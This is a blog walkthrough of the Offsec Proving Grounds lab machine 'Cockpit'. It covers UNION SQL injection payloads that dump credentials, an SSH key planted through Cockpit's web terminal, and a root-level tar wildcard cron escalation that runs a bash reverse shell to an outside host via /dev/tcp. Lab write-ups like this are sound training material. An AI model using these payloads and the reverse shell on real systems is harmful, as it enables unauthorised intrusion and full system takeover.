---
layout: post
title: "Offsec Proving Grounds - Cockpit Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2025-11-29
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, sqli, cron, ssh]
img: ":2025-11-29-cockpit/Pasted-image-20251129092320.png"
image_viewer_on: true
image_lazy_loader_on: true
---

# Cockpit — Proving Grounds

**IP:** 192.168.199.10
**OS:** Ubuntu 20.04.6 LTS
**Stack:** Apache 2.4.41 / custom PHP app (blazeDB) / Cockpit web service 198-220
**Vulnerability chain:** SQLi UNION injection in `login.php` → `blazeDB` user dump → `james:canttouchhhthiss@455152` → Cockpit terminal (port 9090) → SSH key injection → `james@blaze` → `local.txt` → tar wildcard cron (`tar -czvf ... *`) → `--checkpoint-action` exec → root

---

## 1. Overview

Cockpit runs a custom PHP login page on port 80 backed by MySQL. The login form is vulnerable to UNION-based SQL injection, which exposes credentials from the `blazeDB.users` table. Those credentials work against the Cockpit web management service on port 9090, which provides a built-in web terminal. I used the terminal to inject an SSH public key into james's home directory, then pivoted to SSH. Post-foothold enumeration revealed a root-owned cron job running `tar -czvf /tmp/backup.tar.gz *` in james's home directory. Placing files named `--checkpoint=1` and `--checkpoint-action=exec=sh privesc.sh` in that directory causes tar's wildcard expansion to interpret them as flags, executing `privesc.sh` as root when the cron fires.

---

## 2. Reconnaissance

### 2.1 Port Scan

```bash
nmap -Pn -p- -O -sV -sS -sC -A 192.168.199.10
```

| Port | Service | Version |
|------|---------|---------|
| 22 | SSH | OpenSSH 8.2p1 Ubuntu |
| 80 | HTTP | Apache 2.4.41 — "blaze" PHP app |
| 9090 | HTTPS | Cockpit web service 198-220 |

### 2.2 Web Enumeration

```bash
ffuf -w /opt/seclists/Discovery/Web-Content/raft-small-words.txt -u http://192.168.199.10/FUZZ.php --fc 403
```

Discovered: `login.php`, `home.php`, `db_config.php` (empty response, no source leak), `logout.php`.

Port 9090 served the Cockpit HTTPS management interface — login with OS credentials.

---

## 3. Exploitation

### Step 1 — SQL injection bypass and credential dump

I navigated to `http://192.168.199.10/login.php`. The username field was vulnerable to SQL injection: submitting `admin'-- -` as the username bypassed authentication and landed on the admin dashboard, confirming the injection point.

To dump credentials I intercepted the login POST in Burp and used UNION payloads to enumerate the database:

```
username=' union select 1,@@version,3,4,5-- -&password=x
```

The response leaked the MySQL version, confirming 5-column output. I then dumped all schemas → identified `blazeDB` → enumerated the `users` table → extracted credentials:

```
username=' union select 1,group_concat(username,':',password),3,4,5 from users-- -&password=x
```

Result:
```
admin:canttouchhhthiss@455152
james:canttouchhhthiss@455152
```

**Why it works:** The `username` parameter is interpolated directly into a SQL string without parameterisation. The `'` closes the existing string literal, `union select` appends an attacker-controlled row to the result set, and `-- -` comments out the remainder of the original query.

### Step 2 — Cockpit login and SSH key injection

SSH was configured to accept keys only. I navigated to `https://192.168.199.10:9090/` and logged in as `james:canttouchhhthiss@455152`. Cockpit's web interface provided a full terminal under the Terminal tab.

From the Cockpit terminal I injected my public key:

```bash
mkdir ~/.ssh
echo 'ssh-rsa AAAA...' > ~/.ssh/authorized_keys
chmod 600 ~/.ssh/authorized_keys
chmod 700 ~/.ssh
```

```bash
ssh james@192.168.199.10
# james@blaze:~$
```

---

## 4. Privilege Escalation

### Step 1 — Collect local.txt and enumerate cron

```bash
cat ~/local.txt
# 411c5140b87a4c12ae065fec1f4637bc

cat /etc/crontab
```

The crontab contained a root-owned job:

```
* * * * * root tar -czvf /tmp/backup.tar.gz /home/james/*
```

The wildcard `*` in the source path was the vulnerability. When tar expands `*` in a shell context, filenames that begin with `--` are interpreted as flags.

### Step 2 — Set up the wildcard trap

```bash
# Write a reverse shell
cat > ~/privesc.sh << 'EOF'
#!/bin/bash
bash -i >& /dev/tcp/192.168.45.245/443 0>&1
EOF
chmod +x ~/privesc.sh

# Create the checkpoint flag files
touch ~/--checkpoint=1
touch ~/--checkpoint-action=exec=sh\ privesc.sh
```

Started a listener on port 443, then waited for the cron job to fire.

### Step 3 — Root shell

```
nc -nlvp 443
# root@blaze:~#
```

```bash
cat /root/proof.txt
# fa274c995e3bc7b753eb0d55e25a96d6
```

**Why it works:** `tar`'s argument parser processes filenames that begin with `--` as command-line flags when they appear after glob expansion. The root cron job runs `tar ... /home/james/*` — when that wildcard expands to include `--checkpoint=1` and `--checkpoint-action=exec=sh privesc.sh`, tar executes `privesc.sh` at the checkpoint interval. Since the cron runs as root, the shell spawns with root privileges.

---

## 5. Proof

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

```
blaze
root
fa274c995e3bc7b753eb0d55e25a96d6

inet 192.168.199.10/24
```

**local.txt:** `411c5140b87a4c12ae065fec1f4637bc` (at `/home/james/local.txt`)

---

## 6. What I Learned

**What worked:**
- Intercepting the login POST in Burp and building UNION payloads manually — confirmed injection, determined column count, then extracted the target table in three queries
- Recognising that the Cockpit terminal runs as the OS user, making it a direct path to SSH key injection without needing a reverse shell
- Checking `/etc/crontab` before enumerating SUID binaries — the wildcard cron was immediately visible and the attack was simpler than binary exploitation

**Key takeaway:**
The tar wildcard attack is reliable whenever a cron job or script runs `tar ... *` in a directory a lower-privileged user can write to. The pattern: create `--checkpoint=1`, create `--checkpoint-action=exec=sh <script>`, write the script. When tar expands `*`, it reads those filenames as flags and executes the script as whatever user owns the cron. No sudo entry required.

---

## 7. References

- MySQL UNION injection — pentestmonkey SQL injection cheat sheet
- Cockpit web management terminal — credential reuse across OS and web service
- Tar wildcard injection via cron — checkpoint-action flag injection
